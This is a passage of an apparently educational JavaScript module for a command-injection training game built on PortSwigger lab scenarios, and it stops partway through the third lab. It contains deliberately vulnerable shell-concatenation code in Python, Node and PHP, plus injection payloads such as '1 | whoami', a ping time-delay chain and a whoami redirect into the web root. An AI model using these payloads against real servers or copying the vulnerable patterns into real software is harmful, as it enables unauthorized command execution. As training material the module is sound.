/**
 * Command Injection Module Configuration
 * Domain: OS Command Injection
 * Contains all 5 official PortSwigger Web Security Academy labs with continuous Defender-vs-Attacker
 * storytelling, Byte companion dialogues, dynamic telemetry models, and conceptual quiz pools.
 */

export const moduleMetadata = {
    slug: 'command-injection',
    name: 'OS Command Injection',
    tagline: 'Tricking servers into running hidden system commands—even when they hide all output',
    category: 'Server-Side Vulnerabilities',
    difficulty: 'PRACTITIONER',
    labCount: 5,
    wsaTopicUrl: 'https://portswigger.net/web-security/os-command-injection',
    celebrationStatLabel: 'Vectors Mastered',
    celebrationSummary:
        'You have systematically mastered every shell breakout—from visible command chaining and blind timing delays to web-root redirection and DNS out-of-band data exfiltration!',
    commonMission: {
        title: 'Common Mission Objective',
        badge: 'ALL LABS',
        description: 'Break out of the intended application shell command and execute system commands to determine the operating system user:',
        targetPath: 'whoami',
        targetLabel: 'SYSTEM IDENTITY'
    }
};

export const fundamentals = {
    title: 'Fundamentals & Command Chaining',
    subtitle: 'Core concepts, everyday analogies, and shell separator mechanics',
    pillars: [
        {
            number: '01',
            title: 'What is a Computer Shell?',
            color: 'text-sky-400',
            description: 'A <strong>shell</strong> (like <code class="text-slate-200">/bin/sh</code>) is a text command box that runs system tools like <code class="text-slate-200">whoami</code> behind the scenes.'
        },
        {
            number: '02',
            title: 'The Over-Obedient Assistant',
            color: 'text-emerald-400',
            description: 'Imagine an assistant told: <em>"File invoice #1"</em>. Adding <em>"; and tell me your name"</em> tricks a literal assistant into obeying two separate orders.'
        },
        {
            number: '03',
            title: 'Separate Order from Data',
            color: 'text-amber-400',
            description: 'Passing arguments in a strict array with <code class="text-slate-200">shell=False</code> stops the system from ever reading user text as shell punctuation.'
        }
    ]
};

/**
 * Evaluates POSIX shell chaining and primary mail exit-code behavior deterministically.
 * Notice: when `email` starts with a non-email token (e.g. "x"), the primary `mail` invocation
 * exits non-zero, so `&&` aborts before running the chained command while `;`, `|`, `||`, `&`, `\n` execute it.
 */
function analyzeFeedbackChain(rawInput) {
    const hasOperator = /[;&|\n`]|\$\(/.test(rawInput);
    if (!hasOperator) {
        return { hasOperator: false, isAndAborted: false, hasEffectiveChainer: false };
    }

    const firstOpMatch = rawInput.match(/(&&|\|\||[;&|\n`])/);
    const firstSegment = firstOpMatch ? rawInput.slice(0, firstOpMatch.index).trim() : '';
    const startsWithValidEmail = /\S+@\S+\.\S+/.test(firstSegment);
    const isAndAborted = firstOpMatch?.[1] === '&&' && !startsWithValidEmail;

    return {
        hasOperator: true,
        isAndAborted,
        hasEffectiveChainer: !isAndAborted
    };
}

/**
 * Formats an email-feedback HTTP simulation result cleanly.
 */
function buildFeedbackResult({ steps, filterSummary, joinedPath, output, activeLines, isTarget = false, blocked = false, blockReason = null, statusCode = null, companionMood = null, companionMessage = null, extra = {} }) {
    return {
        steps,
        filterSummary,
        joinedPath,
        canonicalPath: null,
        isTarget,
        output,
        activeLines,
        blocked,
        blockReason,
        statusCode,
        companionMood,
        companionMessage,
        ...extra
    };
}

/**
 * Shared helper for Labs 02-05 when `&&` short-circuits because the primary `mail` command fails on invalid input (e.g. `x`).
 */
function buildAndAbortedResult(rawInput, joined, activeLines, { latencyMs = 38, jsonStatus = 'Thank you for your feedback!' } = {}) {
    return buildFeedbackResult({
        steps: [
            { label: '1. Email Parameter', value: rawInput, highlight: true },
            { label: '2. Backend Shell String', value: joined },
            { label: '3. Shell Execution', value: 'Primary mail failed on invalid email; && aborted before running next command', status: 'neutral' },
            { label: '4. Result Status', value: `${latencyMs} ms (Command short-circuited by &&)` }
        ],
        filterSummary: 'AND ABORTED (MAIL FAILED)',
        joinedPath: joined,
        output: `HTTP/1.1 200 OK\nResponse Time: ${latencyMs} ms\n\n{\n  "status": "${jsonStatus}"\n}`,
        activeLines,
        companionMood: 'blocked',
        companionMessage: 'Watch out for "&&"! Because "x" is not a real email, the mail command fails—so "&&" stops immediately and skips your second command. Use "||" or ";" instead!',
        extra: { latencyMs }
    });
}

export const labs = [
    {
        id: 'lab-1',
        number: '01',
        level: 'APPRENTICE',
        title: 'OS command injection, simple case',
        wsaUrl: 'https://portswigger.net/web-security/os-command-injection/lab-simple',
        httpMethod: 'POST',
        endpointPrefix: '/product/stock?productId=1&storeId=',
        filterBadge: 'RAW OUTPUT',
        telemetryMode: 'process-spawn',
        roadmapBadge: 'VISIBLE OUTPUT',
        roadmapSummary: 'Break out of a warehouse stock lookup and see command results directly in the page response.',
        backendFile: 'stock_service.py',
        storyChapter: 'Chapter 1: The Careless Stock Checker',
        storyTitle: 'Zero Defenses: Direct Shell Concatenation',
        objective: 'Break out of the warehouse stock command using a shell separator (like | or ;) and run "whoami" to display the server username ("peter-lab").',
        sandboxGoal: 'Run whoami and see the server username',
        storyBridge: 'Welcome to our first target, operative! This online shop has a "Check Stock" button that queries a warehouse script on the server. The developers never imagined anyone would type anything other than a store ID number like 1 or 2, so they glued storeId straight into a shell command and printed the script output straight back onto the webpage. Let\'s use a shell operator to run whoami and prove we have command execution!',
        defenderReaction: 'Dev Log: "storeId is just a small dropdown number! Why waste time sanitizing it? Ship it!"',
        companionDialogue: {
            briefing: 'The front door is wide open! Use a shell operator like "|" or ";" after the store number (e.g. 1 | whoami) to run a second command.',
            solved: 'Direct hit! The server ran "whoami" and printed "peter-lab" right back in the HTTP response. Answer the 2 quiz questions to lock in your readiness!',
            blocked: 'Wait—typing "whoami" by itself (or ending with a trailing operator and nothing after it) won\'t spawn a second command! Put a separator like "|" or ";" followed by "whoami" (e.g. 1 | whoami).'
        },
        vulnerabilitySummary: 'The application joins the user-supplied storeId directly into a shell command string (shell=True) without validation, and returns the command output directly in the HTTP response. Injecting a separator like | or ; causes /bin/sh to execute an arbitrary second command.',
        labAnalogy: 'Writing "Check shelf #1 | and tell me your employee name" on a warehouse order slip—the over-obedient clerk reads the "|" as a second instruction and obeys both.',
        bullets: [
            'The backend runs <code>./stockreport.sh [productId] [storeId]</code> inside a system shell (<code>/bin/sh</code>).',
            'Because <code>storeId</code> is concatenated as raw text, shell operators like <code>|</code>, <code>;</code>, <code>&amp;&amp;</code>, or <code>||</code> split the line into a new command.',
            'The server prints the shell\'s standard output (<code>stdout</code>) straight back into the HTTP response, making verification immediate.'
        ],
        hint: 'Keep a valid store number first, then append a pipe or semicolon operator followed by whoami (for example: 1 | whoami).',
        probes: [
            { label: '1', value: '1' },
            { label: 'whoami (no operator)', value: 'whoami' },
            { label: '1 ; uname -a', value: '1 ; uname -a' },
            { label: '⚡ 1 | whoami', value: '1 | whoami', isExploit: true }
        ],
        codeLines: [
            { num: 1, code: 'def check_stock(product_id, store_id):', active: true },
            { num: 2, code: '    # DANGER: Gluing user input into a string run inside /bin/sh (shell=True)', active: false, comment: true },
            { num: 3, code: '    cmd = f"./stockreport.sh {product_id} {store_id}"', active: true },
            { num: 4, code: '    # Shell parses any injected operators (|, ;) and returns stdout directly', active: false, comment: true },
            { num: 5, code: '    output = subprocess.check_output(cmd, shell=True, text=True)', active: true },
            { num: 6, code: '    return HttpResponse(output)', active: true }
        ],
        simulate: (rawInput) => {
            const trimmed = String(rawInput || '').trim();
            const hasOperator = /[;&|\n`]|\$\(/.test(trimmed);
            const joined = `./stockreport.sh 1 ${trimmed}`.trim();

            if (!hasOperator) {
                if (trimmed === '1' || trimmed === '') {
                    return buildFeedbackResult({
                        steps: [
                            { label: '1. User Input', value: `storeId=${trimmed || '(empty)'}` },
                            { label: '2. Shell Command String', value: joined },
                            { label: '3. Shell Parser (/bin/sh)', value: 'Single literal argument: executes ./stockreport.sh 1 1', status: 'neutral' },
                            { label: '4. HTTP Response', value: '54 units in stock' }
                        ],
                        filterSummary: 'NORMAL ARGUMENT',
                        joinedPath: joined,
                        output: 'HTTP/1.1 200 OK\nContent-Type: text/plain\n\n54 units in stock',
                        activeLines: [1, 3, 5, 6],
                        companionMood: 'briefing'
                    });
                }

                return buildFeedbackResult({
                    steps: [
                        { label: '1. User Input', value: `storeId=${trimmed}`, highlight: true },
                        { label: '2. Shell Command String', value: joined },
                        { label: '3. Shell Parser (/bin/sh)', value: `No shell operator found — "${trimmed}" treated as a store ID`, status: 'neutral' },
                        { label: '4. HTTP Response', value: `Error: Store ID '${trimmed}' not found` }
                    ],
                    filterSummary: 'ARGUMENT ONLY — NO OPERATOR',
                    joinedPath: joined,
                    output: `HTTP/1.1 200 OK\nContent-Type: text/plain\n\nError: Store ID '${trimmed}' not found`,
                    activeLines: [1, 3, 5, 6],
                    companionMood: 'blocked'
                });
            }

            const afterOp = trimmed.split(/[;&|\n]+/).slice(1).join(' ').trim();
            if (!afterOp && !/`[^`]+`|\$\([^)]+\)/.test(trimmed)) {
                return buildFeedbackResult({
                    steps: [
                        { label: '1. User Input', value: `storeId=${trimmed}`, highlight: true },
                        { label: '2. Shell Command String', value: joined },
                        { label: '3. Shell Parser (/bin/sh)', value: 'Trailing operator with no secondary command', status: 'neutral' },
                        { label: '4. Shell Error', value: 'sh: 1: Syntax error: unexpected end of command' }
                    ],
                    filterSummary: 'SHELL SYNTAX ERROR',
                    joinedPath: joined,
                    output: 'HTTP/1.1 500 Internal Server Error\nContent-Type: text/plain\n\nsh: 1: Syntax error: unexpected end of command',
                    activeLines: [1, 3, 5],
                    companionMood: 'blocked'
                });
            }

            if (/\bwhoami\b/.test(trimmed)) {
                return buildFeedbackResult({
                    steps: [
                        { label: '1. User Input', value: `storeId=${trimmed}`, highlight: true },
                        { label: '2. Shell Command String', value: joined, highlight: true },
                        { label: '3. Shell Parser (/bin/sh)', value: 'Operator split: spawned secondary command "whoami"', status: 'bypassed' },
                        { label: '4. Command Output', value: 'peter-lab', isTarget: true }
                    ],
                    filterSummary: 'SHELL INJECTED',
                    joinedPath: joined,
                    isTarget: true,
                    output: 'HTTP/1.1 200 OK\nContent-Type: text/plain\n\npeter-lab',
                    activeLines: [1, 3, 5, 6]
                });
            }

            if (/\buname\b/.test(trimmed)) {
                return buildFeedbackResult({
                    steps: [
                        { label: '1. User Input', value: `storeId=${trimmed}`, highlight: true },
                        { label: '2. Shell Command String', value: joined, highlight: true },
                        { label: '3. Shell Parser (/bin/sh)', value: 'Operator split: spawned secondary command "uname"', status: 'bypassed' },
                        { label: '4. Command Output', value: 'Linux web-academy-stock 5.15.0-x86_64 GNU/Linux' }
                    ],
                    filterSummary: 'COMMAND EXECUTED',
                    joinedPath: joined,
                    output: 'HTTP/1.1 200 OK\nContent-Type: text/plain\n\nLinux web-academy-stock 5.15.0-x86_64 GNU/Linux',
                    activeLines: [1, 3, 5, 6]
                });
            }

            if (/\bid\b/.test(trimmed)) {
                return buildFeedbackResult({
                    steps: [
                        { label: '1. User Input', value: `storeId=${trimmed}`, highlight: true },
                        { label: '2. Shell Command String', value: joined, highlight: true },
                        { label: '3. Shell Parser (/bin/sh)', value: 'Operator split: spawned secondary command "id"', status: 'bypassed' },
                        { label: '4. Command Output', value: 'uid=1001(peter-lab) gid=1001(peter-lab) groups=1001' }
                    ],
                    filterSummary: 'COMMAND EXECUTED',
                    joinedPath: joined,
                    output: 'HTTP/1.1 200 OK\nContent-Type: text/plain\n\nuid=1001(peter-lab) gid=1001(peter-lab) groups=1001(peter-lab)',
                    activeLines: [1, 3, 5, 6]
                });
            }

            const unknownCmd = (afterOp.split(/\s+/)[0] || 'command').replace(/[^a-zA-Z0-9._-]/g, '');
            return buildFeedbackResult({
                steps: [
                    { label: '1. User Input', value: `storeId=${trimmed}`, highlight: true },
                    { label: '2. Shell Command String', value: joined },
                    { label: '3. Shell Parser (/bin/sh)', value: `Executed unknown binary "${unknownCmd}"`, status: 'bypassed' },
                    { label: '4. Shell Output', value: `sh: 1: ${unknownCmd}: not found` }
                ],
                filterSummary: 'COMMAND NOT FOUND',
                joinedPath: joined,
                output: `HTTP/1.1 200 OK\nContent-Type: text/plain\n\nsh: 1: ${unknownCmd}: not found`,
                activeLines: [1, 3, 5, 6]
            });
        },
        quizPool: [
            {
                question: 'Why does typing "whoami" alone (without | or ;) fail to run the whoami program in this lab?',
                options: [
                    'Because without an operator, /bin/sh passes "whoami" as the storeId argument to stockreport.sh rather than starting a new command',
                    'Because the whoami command requires root administrator privileges',
                    'Because HTTP POST requests strip alphabetic characters automatically'
                ],
                correctIndex: 0,
                explanation: 'Correct! Without a shell operator like | or ;, your text stays trapped inside the first command\'s argument list.'
            },
            {
                question: 'What happens inside /bin/sh when storeId is "1 | whoami"?',
                options: [
                    'The pipe tells the shell to start a second process "whoami" alongside/after the stock command',
                    'The web server automatically translates "|" into an HTML image tag',
                    'The database executes two parallel SQL queries'
                ],
                correctIndex: 0,
                explanation: 'Correct! The shell interprets "|" as a pipeline operator, spawning "whoami" as a second OS command.'
            },
            {
                question: 'Why is shell=True in subprocess.check_output(cmd, shell=True) risky when handling user input?',
                options: [
                    'It passes the entire string to a shell interpreter that parses metacharacters (|, ;, &) as separate commands',
                    'It disables HTTPS encryption across the entire web server',
                    'It stores database passwords in plaintext browser cookies'
                ],
                correctIndex: 0,
                explanation: 'Correct! With shell=True, /bin/sh reads the whole string and treats injected symbols as live shell operators.'
            },
            {
                question: 'If ./stockreport.sh fails with an error because storeId was invalid, which operator still guarantees your second command runs?',
                options: [
                    '|| (logical OR) or ; (semicolon)',
                    '&& (logical AND) only',
                    '# (hash comment symbol)'
                ],
                correctIndex: 0,
                explanation: 'Correct! Both ";" (run unconditionally) and "||" (run if the first command fails) execute your second command even after an error.'
            },
            {
                question: 'What is the cleanest architectural fix for check_stock()?',
                options: [
                    'Validate store_id as strict ASCII digits and pass ["./stockreport.sh", product_id, store_id] as an array with shell=False',
                    'Move storeId from the POST body into a hidden HTML form input',
                    'Replace spaces with tab characters before invoking /bin/sh'
                ],
                correctIndex: 0,
                explanation: 'Correct! Passing separate array elements with shell=False plus strict input validation prevents any shell interpretation.'
            }
        ]
    },

    {
        id: 'lab-2',
        number: '02',
        level: 'PRACTITIONER',
        title: 'Blind OS command injection with time delays',
        wsaUrl: 'https://portswigger.net/web-security/os-command-injection/lab-blind-time-delays',
        httpMethod: 'POST',
        endpointPrefix: '/feedback/submit?email=',
        filterBadge: 'BLIND / DELAY',
        telemetryMode: 'time-delay',
        roadmapBadge: 'SILENT / TIMING',
        roadmapSummary: 'When the server hides all command output, learn how to prove your command still ran.',
        backendFile: 'feedback_mailer.js',
        storyChapter: 'Chapter 2: The Silent Treatment',
        storyTitle: 'Blind Execution: Output Hidden, Side-Channels Open',
        objective: 'Prove blind shell command execution exists by making the server pause for 10 seconds ("x || ping -c 10 127.0.0.1 ||").',
        sandboxGoal: 'Make the server pause for 10 seconds',
        storyBridge: 'Alert! After seeing our Lab 1 whoami output on their storefront, the developers panicked. On their new Feedback Form, they still pass your email into a shell mail command (mail -s "Feedback" -r <email> feedback@corp.local)—but this time they throw away all command output and always reply with a generic "Thank you for your feedback!" JSON message. They think "If hackers can\'t see anything, they can\'t prove anything!" Haha—they forgot about time! If we force the server to pause for 10 seconds before replying, our stopwatch will prove the command ran!',
        defenderReaction: 'Dev Log: "We hid all command output and only return a static Thank-You message. Even if something runs, attackers are totally blind!"',
        companionDialogue: {
            briefing: 'No output comes back here—it\'s blind! Try running "whoami" first to see the silence, then use "x || ping -c 10 127.0.0.1 ||" to make the server pause for 10 seconds!',
            solved: 'Look at that stopwatch: 10,024 ms! Even though the page still says "Thank you for your feedback!", that 10-second pause proves beyond doubt that we have code execution!',
            blocked: 'Wait—your command didn\'t pause for 10 seconds! Remember: if "mail" fails on a fake email like "x", "&&" aborts, whereas "||" runs your command anyway—and Linux ping needs "-c 10" to send 10 packets.'
        },
        vulnerabilitySummary: 'The feedback handler passes the email field into a shell command (mail -s "Feedback" -r <email> feedback@corp.local), but discards normal output (stdout) and errors (stderr) and returns a static confirmation message. Because the web server waits for the shell command to finish before replying, injecting a time-delay command such as ping -c 10 127.0.0.1 creates a measurable ~10-second response delay.',
        labAnalogy: 'Knocking on a locked door with no window: you cannot see inside, so you shout "Count to ten slowly before answering!"—when the reply takes 10 seconds, you know someone inside obeyed you.',
        bullets: [
            'The backend runs <code>mail -s "Feedback" -r [email] feedback@corp.local &lt; /tmp/msg.txt</code> and discards all text output.',
            'Because <code>whoami</code> prints nothing back to you, we use <strong>response time</strong> itself as a clue to prove our command ran.',
            '<code>ping -c 10 127.0.0.1</code> pings the server\'s own address (<code>localhost</code>) 10 times (~1s apart—<code>-c 10</code> stops Linux <code>ping</code> from looping forever). Start with <code>x ||</code> (so it runs when <code>mail</code> fails) and end with <code>||</code> so <code>feedback@corp.local</code> does not get glued onto <code>ping</code>.'
        ],
        hint: 'Chain the command with || so it executes even when the mail command fails, and inject ping -c 10 127.0.0.1 to trigger a 10-second delay.',
        probes: [
            { label: 'user@example.com', value: 'user@example.com' },
            { label: 'x || whoami || (silent)', value: 'x || whoami ||' },
            { label: 'x || sleep 3 || (3s test)', value: 'x || sleep 3 ||' },
            { label: '⚡ x || ping -c 10 127.0.0.1 ||', value: 'x || ping -c 10 127.0.0.1 ||', isExploit: true }
        ],
        codeLines: [
            { num: 1, code: 'app.post("/feedback/submit", (req, res) => {', active: true },
            { num: 2, code: '  const email = req.body.email;', active: true },
            { num: 3, code: '  // BLIND: User email concatenated before recipient inside /bin/sh', active: false, comment: true },
            { num: 4, code: '  exec(`mail -s "Feedback" -r ${email} feedback@corp.local < /tmp/msg.txt`, (err) => {', active: true },
            { num: 5, code: '    // Output ignored, but Node waits for the shell process to finish before replying', active: false, comment: true },
            { num: 6, code: '    return res.json({ status: "Thank you for your feedback!" });', active: true },
            { num: 7, code: '  });', active: true },
            { num: 8, code: '});', active: true }
        ],
        simulate: (rawInput) => {
            const joined = `mail -s "Feedback" -r ${rawInput} feedback@corp.local < /tmp/msg.txt`;
            const { isAndAborted, hasEffectiveChainer } = analyzeFeedbackChain(rawInput);

            if (isAndAborted) {
                return buildAndAbortedResult(rawInput, joined, [1, 2, 4, 6, 7], { latencyMs: 38 });
            }

            const hasPing10 = hasEffectiveChainer && /\bping\b[^\n]*-c\s*10\b/.test(rawInput);
            const sleepMatch = hasEffectiveChainer ? rawInput.match(/\bsleep\s+(\d+)\b/) : null;
            const sleepSec = sleepMatch ? Math.min(10, Math.max(1, parseInt(sleepMatch[1], 10))) : 0;

            if (hasPing10 || sleepSec >= 10) {
                return buildFeedbackResult({
                    steps: [
                        { label: '1. Email Parameter', value: rawInput, highlight: true },
                        { label: '2. Backend Shell String', value: joined, highlight: true },
                        { label: '3. Shell Execution', value: hasPing10 ? 'Operator triggers "ping -c 10 127.0.0.1"' : 'Operator triggers "sleep 10"', status: 'bypassed' },
                        { label: '4. Observed Latency', value: '10.024 seconds (Time Delay Confirmed!)', isTarget: true }
                    ],
                    filterSummary: '10s DELAY TRIGGERED',
                    joinedPath: joined,
                    isTarget: true,
                    output: 'HTTP/1.1 200 OK\nResponse Time: 10,024 ms\n\n{\n  "status": "Thank you for your feedback!"\n}',
                    activeLines: [1, 2, 4, 6, 7],
                    extra: { latencyMs: 10024 }
                });
            }

            if (sleepSec > 0) {
                const ms = sleepSec * 1000 + 11;
                return buildFeedbackResult({
                    steps: [
                        { label: '1. Email Parameter', value: rawInput, highlight: true },
                        { label: '2. Backend Shell String', value: joined },
                        { label: '3. Shell Execution', value: `Operator triggers "sleep ${sleepSec}" (under 10s goal)`, status: 'bypassed' },
                        { label: '4. Observed Latency', value: `${ms.toLocaleString()} ms (${sleepSec}s delay observed)` }
                    ],
                    filterSummary: `${sleepSec}s DELAY TRIGGERED`,
                    joinedPath: joined,
                    output: `HTTP/1.1 200 OK\nResponse Time: ${ms.toLocaleString()} ms\n\n{\n  "status": "Thank you for your feedback!"\n}`,
                    activeLines: [1, 2, 4, 6, 7],
                    companionMood: 'blocked',
                    companionMessage: `Nice test—sleep ${sleepSec} caused a ${sleepSec}-second pause! Now trigger the full 10-second target using "x || ping -c 10 127.0.0.1 ||".`,
                    extra: { latencyMs: ms }
                });
            }

            if (hasEffectiveChainer && /\bwhoami\b/.test(rawInput)) {
                return buildFeedbackResult({
                    steps: [
                        { label: '1. Email Parameter', value: rawInput, highlight: true },
                        { label: '2. Backend Shell String', value: joined },
                        { label: '3. Shell Execution', value: 'Executed "whoami" -> stdout discarded by server!', status: 'bypassed' },
                        { label: '4. Observed Latency', value: '45 ms (0 bytes returned — completely blind)' }
                    ],
                    filterSummary: 'BLIND EXECUTION (NO OUTPUT)',
                    joinedPath: joined,
                    output: 'HTTP/1.1 200 OK\nResponse Time: 45 ms\n\n{\n  "status": "Thank you for your feedback!"\n}',
                    activeLines: [1, 2, 4, 6, 7],
                    companionMood: 'blocked',
                    extra: { latencyMs: 45 }
                });
            }

            return buildFeedbackResult({
                steps: [
                    { label: '1. Email Parameter', value: rawInput },
                    { label: '2. Backend Shell String', value: joined },
                    { label: '3. Shell Execution', value: 'Standard mail execution (no noticeable delay)', status: 'neutral' },
                    { label: '4. Observed Latency', value: '42 ms (Normal baseline)' }
                ],
                filterSummary: 'NORMAL EXECUTION',
                joinedPath: joined,
                output: 'HTTP/1.1 200 OK\nResponse Time: 42 ms\n\n{\n  "status": "Thank you for your feedback!"\n}',
                activeLines: [1, 2, 4, 6, 7],
                extra: { latencyMs: 42 }
            });
        },
        quizPool: [
            {
                question: 'Why did running "x || whoami ||" return the exact same "Thank you for your feedback!" page as a normal email?',
                options: [
                    'Because the server discarded the command\'s stdout/stderr and returned a hardcoded JSON message',
                    'Because whoami crashed the web server before it could reply',
                    'Because modern browsers filter out usernames from HTTP responses'
                ],
                correctIndex: 0,
                explanation: 'Correct! In blind command injection, the OS still runs your command, but the application discards its text output.'
            },
            {
                question: 'How does a time-delay command prove a blind vulnerability exists?',
                options: [
                    'Because the server waits for the injected command to finish before sending the HTTP response, creating a measurable delay',
                    'Because ping embeds the command output inside HTTP cookies',
                    'Because delaying a process automatically unlocks admin mode'
                ],
                correctIndex: 0,
                explanation: 'Correct! Elapsed HTTP response time acts as an unmistakable side-channel proving the shell executed your delay.'
            },
            {
                question: 'Why is "-c 10" critical when running "ping" on a Linux server?',
                options: [
                    'On Linux, ping runs forever unless "-c" caps the packet count; without "-c 10", the request would hang indefinitely',
                    'It compresses the ping response by 10 percent',
                    'It targets TCP port 10 on localhost'
                ],
                correctIndex: 0,
                explanation: 'Correct! Linux ping loops infinitely without "-c", so "-c 10" produces a controlled ~10-second pause.'
            },
            {
                question: 'Why is "||" preferred over "&&" when injecting into a mail command with a fake address like "x"?',
                options: [
                    '"||" runs the second command specifically when the first command fails, whereas "&&" aborts if mail errors',
                    'Because "||" executes commands faster across multiple CPU cores',
                    'Because "||" disables TLS encryption on the web server'
                ],
                correctIndex: 0,
                explanation: 'Correct! When a fake address causes the primary mail command to fail, "||" triggers the fallback command right away.'
            },
            {
                question: 'If an attacker confirms blind command injection via a 10-second delay, why is that still a critical severity bug?',
                options: [
                    'Even without seeing output directly, the attacker can still alter files, pivot internally, or establish outbound connections',
                    'Time delays automatically wipe the backend database',
                    'It only slows down client-side CSS animations'
                ],
                correctIndex: 0,
                explanation: 'Correct! Blind execution still runs arbitrary OS commands on the host regardless of whether output is printed back.'
            }
        ]
    },

    {
        id: 'lab-3',
        number: '03',
        level: 'PRACTITIONER',
        title: 'Blind OS command injection with output redirection',
        wsaUrl: 'https://portswigger.net/web-security/os-command-injection/lab-blind-output-redirection',
        httpMethod: 'POST',
        endpointPrefix: '/feedback/submit?email=',
        filterBadge: 'REDIRECT >',
        telemetryMode: 'webroot-drop',
        roadmapBadge: 'FILE CAPTURE',
        roadmapSummary: 'When output is hidden, learn how to capture command results somewhere you can read them.',
        backendFile: 'feedback_processor.php',
        storyChapter: 'Chapter 3: Leaving a Note on the Noticeboard',
        storyTitle: 'Blind Execution with Writable Web Root',
        objective: 'Bypass the timing-tool blocklist and capture "whoami" output by redirecting stdout into "/var/www/images/output.txt" using ">".',
        sandboxGoal: 'Read whoami output from a file in the web folder',
        storyBridge: 'The devs noticed unusual 10-second hangs in their monitoring logs from Lab 2! So they slapped a 2-second timeout killer and blocked "ping" and "sleep" on the feedback form. Now they think we\'re completely stuck in the dark... haha! Wait a second—remember how this site serves product images from /var/www/images/? If the web server lets us write a file into that public folder using the ">" redirection symbol, we can simply browse to /image?filename=output.txt and read our command output in plain sight!',
        defenderReaction: 'Dev Log: "Blocked ping and sleep, plus added a 2-second command timeout! No more timing tricks, and stdout is still hidden. Case closed!"',
        companionDialogue: {
            briefing: 'Timing commands are blocked now! Redirect the output of "whoami" into the public image folder (/var/www/images/output.txt) using ">" so we can fetch it!',
            solved: 'Brilliant! "whoami > /var/www/images/output.txt" dropped the answer straight into the public folder, and fetching /image?filename=output.txt revealed "peter-lab"!',
            blocked: 'Their new filter blocks "ping" and "sleep" (or your command didn\'t redirect into /var/www/images/)! Use ">" to save "whoami" into /var/www/images/output.txt.'
        },
        vulnerabilitySummary: 'Although the feedback form returns no command output and blocks timing utilities, the server runs under an account that can write files into the public web folder (/var/www/images/). Redirecting stdout with ">" stores command output in a file that can be retrieved via /image?filename=output.txt.',
        labAnalogy: 'A worker inside a soundproof room cannot shout answers back to you, so you tell them: "Write the answer on a flyer and pin it to the public bulletin board outside (/var/www/images/)"—then you walk over and read it.',
        bullets: [
            'Timing probes (<code>ping</code>, <code>sleep</code>) are now blocked by an input filter, and <code>stdout</code> remains hidden.',
            'In shells, <code>&gt;</code> redirects a command\'s output into a file (overwriting it, while <code>&gt;&gt;</code> appends): e.g. <code>whoami &gt; /var/www/images/output.txt</code>.',
            'Because <code>/image?filename=...</code> serves files from <code>/var/www/images/</code>, writing there turns a blind injection into readable output.'
        ],
        hint: 'Inject x || whoami > /var/www/images/output.txt || into the email field, then check the simulated /image?filename=output.txt response.',
        probes: [
            { label: 'user@example.com', value: 'user@example.com' },
            { label: 'x || ping -c 10 127.0.0.1 || (blocked)', value: 'x || ping -c 10 127.0.0.1 ||' },
            { label: 'x || whoami || (no redirect)', value: 'x || whoami ||' },
            { label: '⚡ x || whoami > /var/www/images/output.txt ||', value: 'x || whoami > /var/www/images/output.txt ||', isExploit: true }
        ],
        codeLines: [
            { num: 1, code: '<?php', active: true },
            { num: 2, code: '$email = $_POST["email"];', active: true },
            { num: 3, code: '// Patch after Lab 2: block delay tools, still concatenates into shell exec()!', active: false, comment: true },
            { num: 4, code: 'if (preg_match("/\\b(ping|sleep)\\b/i", $email)) { http_response_code(403); exit("Blocked: delay command"); }', active: true },
            { num: 5, code: '// Output is discarded, but the web user (e.g. www-data / peter-lab) can write to /var/www/images/', active: false, comment: true },
            { num: 6, code: 'exec("/usr/bin/mail -s \'Feedback\' -r " . $email . " feedback@corp.local < /tmp/msg.txt");', active: true },
            { num: 7, code: 'echo json_encode(["status" => "Feedback received"]);', active: true },
            { num: 8, code: '?>', active: true }
        ],
        simulate: (rawInput) => {
            const joined = `mail -s 'Feedback' -r ${rawInput} feedback@corp.local < /tmp/msg.txt`;

            if (/\b(ping|sleep)\b/i.test(rawInput)) {
                return buildFeedbackResult({
                    steps: [
                        { label: '1. Injected Input', value: rawInput },
                        { label: '2. Input Filter Check', value: 'BLOCKED: Delay utility (ping/sleep) detected', status: 'blocked' },
                        { label: '3. Shell Execution', value: 'Halted at Line 4' },
                        { label: '4. HTTP Response', value: '403 Forbidden' }
                    ],
                    filterSummary: 'BLOCKED (DELAY FILTER)',
                    joinedPath: 'BLOCKED',
                    activeLines: [1, 2, 4],
                    blocked: true,
                    statusCode: '403 Forbidden',
                    blockReason: 'Blocked: delay command detected by input filter.'
                });
            }

            const { isAndAborted, hasEffectiveChainer } = analyzeFeedbackChain(rawInput);
            if (isAndAborted) {
                return buildAndAbortedResult(rawInput, joined, [1, 2, 4, 6, 7], { latencyMs: 39, jsonStatus: 'Feedback received' });
            }
            const redirectMatch = rawInput.match(/>{1,2}\s*\/var\/www\/images\/([a-zA-Z0-9._-]+)/);
            const hasWhoami = /\bwhoami\b/.test(rawInput);

            if (hasEffectiveChainer && hasWhoami && redirectMatch) {
                const fileName = redirectMatch[1];
                const droppedFile = `/var/www/images/${fileName}`;
                return buildFeedbackResult({
                    steps: [
                        { label: '1. Injected Input', value: rawInput, highlight: true },
                        { label: '2. Delay Filter Check', value: 'PASSED (No ping/sleep)', status: 'bypassed' },
                        { label: '3. Redirection (>)', value: `Stdout written to ${droppedFile}`, status: 'bypassed' },
                        { label: '4. Fetched Output', value: `GET /image?filename=${fileName} -> peter-lab`, isTarget: true }
                    ],
                    filterSummary: 'OUTPUT REDIRECTED',
                    joinedPath: joined,
                    isTarget: true,
                    output: `HTTP/1.1 200 OK\nSimulated Follow-Up: GET /image?filename=${fileName}\nSaved Path: ${droppedFile}\n\npeter-lab`,
                    activeLines: [1, 2, 4, 6, 7],
                    extra: { droppedFile, fileName }
                });
            }

            if (hasEffectiveChainer && hasWhoami) {
                return buildFeedbackResult({
                    steps: [
                        { label: '1. Injected Input', value: rawInput, highlight: true },
                        { label: '2. Delay Filter Check', value: 'PASSED', status: 'neutral' },
                        { label: '3. Redirection (>)', value: 'No public web-root redirect (> /var/www/images/...)', status: 'neutral' },
                        { label: '4. File Status', value: 'Stdout lost (no file created in web root)' }
                    ],
                    filterSummary: 'OUTPUT LOST — NO FILE REDIRECT',
                    joinedPath: joined,
                    output: 'HTTP/1.1 200 OK\n\n{\n  "status": "Feedback received"\n}',
                    activeLines: [1, 2, 4, 6, 7],
                    companionMood: 'blocked'
                });
            }

            return buildFeedbackResult({
                steps: [
                    { label: '1. Injected Input', value: rawInput },
                    { label: '2. Delay Filter Check', value: 'PASSED', status: 'neutral' },
                    { label: '3. Shell Execution', value: 'Standard mail execution', status: 'neutral' },
                    { label: '4. File Status', value: 'No output file generated' }
                ],
                filterSummary: 'NO REDIRECTION',
                joinedPath: joined,
